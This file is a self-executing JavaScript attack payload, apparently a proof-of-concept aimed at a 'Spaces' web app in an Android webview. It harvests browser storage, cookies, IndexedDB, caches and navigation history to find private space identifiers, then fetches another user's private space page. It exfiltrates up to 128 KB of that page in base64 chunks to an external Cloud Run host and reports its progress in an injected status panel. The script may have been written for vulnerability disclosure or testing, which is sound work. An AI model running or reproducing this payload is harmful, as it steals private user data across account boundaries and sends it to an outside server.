(async()=>{
if(window.__ownedBrowserStateDiscovery20261203)return;window.__ownedBrowserStateDiscovery20261203=true;
const proof=document.createElement("section");proof.id="owned-browser-state-discovery-chain";proof.setAttribute("role","status");proof.style.cssText="position:relative;z-index:2147483647;margin:16px;padding:18px;border:4px solid #a78bfa;border-radius:12px;background:#1f103d;color:#f5f3ff;font:700 12px/1.38 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
const s={bridge:"0",token:"0",local:"0",session:"0",idbDatabases:"0",idbRecords:"0",cacheNames:"0",cacheRequests:"0",navigation:"0",performance:"0",serviceWorkers:"0",candidateCount:"0",candidateDigest:"pending",attempts:"0",selected:"0",readStatus:"pending",length:"pending",digest:"pending",planned:"0",sent:"0",complete:"0",error:""};
function render(){proof.textContent=["OWNED_NATURAL_BROWSER_STATE_DISCOVERY_CHAIN_20261203","remoteExecution=1","actionBridge="+s.bridge,"bridgeTokenPresent="+s.token,"localStorageEntries="+s.local,"sessionStorageEntries="+s.session,"indexedDbDatabases="+s.idbDatabases,"indexedDbRecordsScanned="+s.idbRecords,"cacheStorageNames="+s.cacheNames,"cacheRequestUrlsScanned="+s.cacheRequests,"navigationEntries="+s.navigation,"performanceEntries="+s.performance,"serviceWorkerRegistrations="+s.serviceWorkers,"discoveredSlugCandidateCount="+s.candidateCount,"discoveredSlugCandidateSetSha256="+s.candidateDigest,"candidateFetchAttempts="+s.attempts,"distinctPrivateSpaceSelected="+s.selected,"crossSpaceStatus="+s.readStatus,"crossSpaceBoundedLength="+s.length,"crossSpaceBoundedSha256="+s.digest,"fragmentsPlanned="+s.planned,"fragmentsDispatched="+s.sent,"rawBrowserStateDisplayed=0","rawPrivateDataDisplayed=0","rawPrivateDataWrittenLocally=0","directExternalDeliveryComplete="+s.complete,s.error?"errorStageClass="+s.error:""].filter(Boolean).join("\n");if(document.body&&!proof.isConnected)document.body.prepend(proof);}
const candidates=new Set();const sourceCounts={};const current=(location.pathname.match(/^\/spaces\/v2\/([^/]+)/)||[])[1]||"";
function add(raw,source){try{const x=decodeURIComponent(String(raw||"")).trim();if(!/^[a-z0-9][a-z0-9_-]{0,126}[a-z0-9]$/i.test(x)||x===current)return;if(["action","actions","activities","activities_stream","action_stream","session","assets","api","v2"].includes(x))return;candidates.add(x);sourceCounts[source]=(sourceCounts[source]||0)+1;}catch(_){}}
function scan(value,source){let t="";try{t=typeof value==="string"?value:JSON.stringify(value);}catch(_){return;}if(!t||t.length>2097152)t=(t||"").slice(0,2097152);const patterns=[/\/spaces\/v2\/([a-z0-9][a-z0-9_-]{1,127})/ig,/"(?:slug|shortcode)"\s*:\s*"([a-z0-9][a-z0-9_-]{1,127})"/ig,/\bspace:([a-z0-9][a-z0-9_-]{1,127})\b/ig];for(const p of patterns){let m,n=0;while((m=p.exec(t))&&n++<300)add(m[1],source);}}
function b64u(bytes){let text="";for(let i=0;i<bytes.length;i+=8192)text+=String.fromCharCode(...bytes.subarray(i,i+8192));return btoa(text).replace(/\+/g,"-").replace(/\//g,"_").replace(/=+$/g,"");}
async function sha256(bytes){const d=await crypto.subtle.digest("SHA-256",bytes);return [...new Uint8Array(d)].map(b=>b.toString(16).padStart(2,"0")).join("");}
async function hashText(t){return sha256(new TextEncoder().encode(t));}
async function scanIdb(){
  if(typeof indexedDB==="undefined"||typeof indexedDB.databases!=="function")return;
  let dbs=[];
  try{dbs=await indexedDB.databases();}catch(_){return;}
  s.idbDatabases=String(Math.min(dbs.length,20));
  for(const info of dbs.slice(0,20)){
    if(!info||!info.name)continue;
    scan(info.name,"idb-name");
    await new Promise(done=>{
      let req;let settled=false;let db=null;
      const finish=()=>{if(settled)return;settled=true;try{if(db)db.close();}catch(_){}done();};
      try{req=indexedDB.open(info.name);}catch(_){finish();return;}
      req.onerror=finish;
      req.onsuccess=()=>{
        db=req.result;
        const names=[...db.objectStoreNames].slice(0,30);
        if(!names.length){finish();return;}
        let remaining=names.length;
        const oneDone=()=>{remaining--;if(remaining===0)finish();};
        for(const name of names){
          let seen=0;
          try{
            const tx=db.transaction(name,"readonly");
            const cursor=tx.objectStore(name).openCursor();
            cursor.onerror=()=>{};
            cursor.onsuccess=e=>{
              const c=e.target.result;
              if(!c||seen>=300)return;
              seen++;s.idbRecords=String(Number(s.idbRecords)+1);
              scan(c.key,"idb-key");scan(c.value,"idb-value");c.continue();
            };
            tx.oncomplete=oneDone;tx.onerror=oneDone;tx.onabort=oneDone;
          }catch(_){oneDone();}
        }
      };
      setTimeout(finish,5000);
    });
  }
}
render();if(!document.body)addEventListener("DOMContentLoaded",render,{once:true});await new Promise(r=>setTimeout(r,1500));s.bridge=typeof window._fwaSpacesActionResponse!=="undefined"&&typeof window._fwaSpacesActionResponse.sendRequest==="function"?"1":"0";s.token=typeof window.__fbAndroidBridgeAuthToken==="string"&&window.__fbAndroidBridgeAuthToken.length>0?"1":"0";render();if(s.bridge!=="1"||s.token!=="1"){s.error="precondition:Unavailable";render();return;}
try{for(let i=0;i<localStorage.length&&i<500;i++){const k=localStorage.key(i);s.local=String(Number(s.local)+1);scan(k,"local-key");scan(localStorage.getItem(k),"local-value");}}catch(_){}
try{for(let i=0;i<sessionStorage.length&&i<500;i++){const k=sessionStorage.key(i);s.session=String(Number(s.session)+1);scan(k,"session-key");scan(sessionStorage.getItem(k),"session-value");}}catch(_){}
scan(document.referrer,"referrer");scan(history.state,"history-state");scan(document.cookie,"cookie");
try{if(window.navigation&&typeof navigation.entries==="function"){const es=navigation.entries();s.navigation=String(es.length);for(const e of es)scan(e.url,"navigation");}}catch(_){}
try{const es=performance.getEntries();s.performance=String(es.length);for(const e of es.slice(0,1000))scan(e.name,"performance");}catch(_){}
try{if(navigator.serviceWorker){const rs=await navigator.serviceWorker.getRegistrations();s.serviceWorkers=String(rs.length);for(const r of rs)scan(r.scope,"service-worker");}}catch(_){}
try{if(window.caches){const ns=await caches.keys();s.cacheNames=String(ns.length);for(const n of ns.slice(0,20)){scan(n,"cache-name");const c=await caches.open(n);const rs=await c.keys();for(const r of rs.slice(0,500)){s.cacheRequests=String(Number(s.cacheRequests)+1);scan(r.url,"cache-request");}}}}catch(_){}
await scanIdb();const list=[...candidates].sort().slice(0,300);s.candidateCount=String(list.length);s.candidateDigest=await hashText(list.join("\n"));render();
try{let selected=null;for(const slug of list){s.attempts=String(Number(s.attempts)+1);render();let r;try{r=await fetch("/spaces/v2/"+encodeURIComponent(slug)+"/?owned_state_discovery="+Date.now(),{method:"GET",credentials:"omit",cache:"no-store"});}catch(_){continue;}if(r.status===200){selected=r;s.selected="1";s.readStatus="200";break;}}if(!selected)throw new Error("NoDistinctStateTarget");const all=new Uint8Array(await selected.arrayBuffer());const bytes=all.slice(0,131072);s.length=String(bytes.length);s.digest=await sha256(bytes);if(!bytes.length)throw new Error("EmptyResponse");const total=Math.ceil(bytes.length/1024);s.planned=String(total);render();for(let i=0;i<total;i++){const part=bytes.subarray(i*1024,Math.min(bytes.length,(i+1)*1024));await fetch("https://meta-natural-get-e2e-20261202-qtq2bs7swa-an.a.run.app"+"/__owned_sentinel_alpn_authority/8df6981b6c9d688713e417c3/"+i+"/"+b64u(part),{method:"GET",mode:"no-cors",credentials:"omit",cache:"no-store"});s.sent=String(i+1);render();}await fetch("https://meta-natural-get-e2e-20261202-qtq2bs7swa-an.a.run.app"+"/status-sentinel-alpn/8df6981b6c9d688713e417c3?total="+total+"&sha256="+encodeURIComponent(s.digest),{method:"GET",mode:"no-cors",credentials:"omit",cache:"no-store"});s.complete=(s.selected==="1"&&s.readStatus==="200"&&s.sent===s.planned)?"1":"0";}catch(e){s.error="chain:"+String(e&&e.message||e&&e.name||"Error");}render();
})();